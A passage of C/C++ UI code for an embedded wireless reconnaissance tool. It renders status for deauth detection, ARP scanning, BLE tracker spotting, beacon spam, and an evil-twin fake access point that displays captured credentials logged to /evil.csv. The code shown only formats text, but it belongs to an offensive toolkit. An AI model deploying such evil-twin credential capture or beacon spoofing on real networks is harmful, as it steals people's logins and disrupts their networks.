            pos += snprintf(buf+pos, sizeof(buf)-pos, "Remote IPs (%d):\n", uc);
            for (int i = 0; i < uc && pos < 900; i++) {
                pos += snprintf(buf+pos, sizeof(buf)-pos, "  %s\n", recon_sniff_get_ip(i));
            }
        }
    } else if (recon_is_deauth_detecting()) {
        pos += snprintf(buf+pos, sizeof(buf)-pos, "[ DEAUTH DETECTOR ]\n");
        int count = recon_deauth_detect_count();
        pos += snprintf(buf+pos, sizeof(buf)-pos, "Packets sniffed: %d\n", recon_sniffer_packet_count());
        pos += snprintf(buf+pos, sizeof(buf)-pos, "Deauths detected: %d\n\n", count);

        int ec = recon_get_deauth_event_count();
        if (ec == 0) {
            pos += snprintf(buf+pos, sizeof(buf)-pos, "No attacks detected yet.\nMonitoring channels...\n");
        } else {
            pos += snprintf(buf+pos, sizeof(buf)-pos, "Last events:\n");
            for (int i = ec - 1; i >= 0; i--) {
                uint8_t src[6], dst[6], bssid[6], subtype;
                uint32_t t;
                if (recon_get_deauth_event(i, src, dst, bssid, &subtype, &t)) {
                    pos += snprintf(buf+pos, sizeof(buf)-pos,
                        " -> Src: %02X:%02X:%02X\n    Dst: %02X:%02X:%02X (sub:%02X)\n",
                        src[0], src[1], src[2], dst[0], dst[1], dst[2], subtype);
                }
            }
        }
    } else if (recon_is_arp_scanning()) {
        pos += snprintf(buf+pos, sizeof(buf)-pos, "[ ARP SCAN ]\n");
        if (recon_is_arp_waiting_wifi()) {
            pos += snprintf(buf+pos, sizeof(buf)-pos, "Connecting to WiFi...\n");
        } else {
            pos += snprintf(buf+pos, sizeof(buf)-pos, "Sending ARP requests...\n%d/254\nHosts found: %d\n", recon_arp_scan_progress(), recon_arp_count());
        }
    } else if (recon_is_evil_twin()) {
        pos += snprintf(buf+pos, sizeof(buf)-pos, "[ EVIL TWIN LOG ]\n");
        if (recon_et_has_new_cred()) {
            pos += snprintf(buf+pos, sizeof(buf)-pos, "#%s Captured: %s#\n", RC_G, recon_et_last_cred());
        } else if (strlen(recon_et_last_cred()) > 0) {
            pos += snprintf(buf+pos, sizeof(buf)-pos, "Last captured: %s\n", recon_et_last_cred());
        } else {
            pos += snprintf(buf+pos, sizeof(buf)-pos, "Awaiting credentials on sahte AP...\nLogs saved to /evil.csv\n");
        }
    } else if (recon_is_beacon_spamming()) {
        pos += snprintf(buf+pos, sizeof(buf)-pos, "[ BEACON SPAM LOG ]\nSSIDs broadcasting:\n");
        for (int i = 0; i < recon_beacon_active_count() && i < 8; i++) {
            pos += snprintf(buf+pos, sizeof(buf)-pos, " -> %s\n", beacon_names[i]);
        }
    } else {
        if (wc > 0) {
            pos += snprintf(buf+pos, sizeof(buf)-pos, "WiFi: %d networks\n", wc);
            for (int i = 0; i < wc && i < 10 && pos < 900; i++) {
                const ReconWiFi *n = recon_get_wifi(i);
                if (!n) continue;
                if (n->is_suspicious) {
                    pos += snprintf(buf+pos, sizeof(buf)-pos,
                        "#FF9900 %d. %s (%s) (%s)#\n",
                        i+1, n->ssid[0] ? n->ssid : "(hidden)",
                        strcmp(n->auth, "OPEN") == 0 ? "Unprotected" : "Protected",
                        n->threat_type[0] ? n->threat_type : "ALERT");
                } else {
                    pos += snprintf(buf+pos, sizeof(buf)-pos,
                        " %d. %s (%s)\n",
                        i+1, n->ssid[0] ? n->ssid : "(hidden)",
                        strcmp(n->auth, "OPEN") == 0 ? "Unprotected" : "Protected");
                }
            }
            if (wc > 10) pos += snprintf(buf+pos, sizeof(buf)-pos, " ...+%d more\n", wc-10);
        }
        if (bc > 0) {
            pos += snprintf(buf+pos, sizeof(buf)-pos, "\nBLE: %d devices\n", bc);
            for (int i = 0; i < bc && i < 10 && pos < 900; i++) {
                const BleDevice *d = recon_get_ble(i);
                if (d) {
                    if (d->is_airtag) {
                        pos += snprintf(buf+pos, sizeof(buf)-pos, "#FF9900  %s %s [%d] (AirTag)#\n",
                            d->mac, d->name[0] ? d->name : "?", d->rssi);
                    } else if (d->is_smarttag) {
                        pos += snprintf(buf+pos, sizeof(buf)-pos, "#FF9900  %s %s [%d] (SmartTag)#\n",
                            d->mac, d->name[0] ? d->name : "?", d->rssi);
                    } else if (d->is_flipper) {
                        pos += snprintf(buf+pos, sizeof(buf)-pos, "#FF9900  %s %s [%d] (Flipper)#\n",
                            d->mac, d->name[0] ? d->name : "?", d->rssi);
                    } else if (d->is_meshtastic) {
                        pos += snprintf(buf+pos, sizeof(buf)-pos, "#FF9900  %s %s [%d] (Meshtastic)#\n",
                            d->mac, d->name[0] ? d->name : "?", d->rssi);
                    } else if (d->is_meshcore) {
                        pos += snprintf(buf+pos, sizeof(buf)-pos, "#FF9900  %s %s [%d] (MeshCore)#\n",
                            d->mac, d->name[0] ? d->name : "?", d->rssi);
                    } else if (d->is_camera) {
                        pos += snprintf(buf+pos, sizeof(buf)-pos, "#FF9900  %s %s [%d] (%s)#\n",
                            d->mac, d->name[0] ? d->name : "?", d->rssi, d->camera_type[0] ? d->camera_type : "Camera");
                    } else {
                        pos += snprintf(buf+pos, sizeof(buf)-pos, "  %s %s [%d]\n",
                            d->mac, d->name[0] ? d->name : "?", d->rssi);
                    }
                }
            }
        }
    }
    if (pos > 0) lv_label_set_text(lbl_results, buf);
}

void recon_app_destroy(void) {
    close_ble_radar_overlay();
    if (ble_select_modal) {
        lv_obj_delete(ble_select_modal);
        ble_select_modal = nullptr;
    }
    cont_results = nullptr;

    ip_trc_cleanup();
    adsb_destroy_overlay();
    deauth_radar_destroy_overlay();
    mitm_destroy_overlay();

    if (grp_update_timer) {
        lv_timer_delete(grp_update_timer);
        grp_update_timer = nullptr;
    }
    if (grp_overlay) {
        lv_obj_delete(grp_overlay);
        grp_overlay = nullptr;
    }

    recon_safe_stop_all();
    recon_request_stop();

    if (adsb_airport_modal) { lv_obj_delete(adsb_airport_modal); adsb_airport_modal = nullptr; }
    if (adsb_coords_modal) { lv_obj_delete(adsb_coords_modal); adsb_coords_modal = nullptr; }
    ta_custom_lat = ta_custom_lon = kb_coords = nullptr;
    if (kbd_container) {
        lv_obj_delete(kbd_container);
        kbd_container = nullptr;
    }
    ta_input = nullptr;
    original_ta = nullptr;
    scr = nullptr;
    lbl_status = lbl_results = nullptr;
}

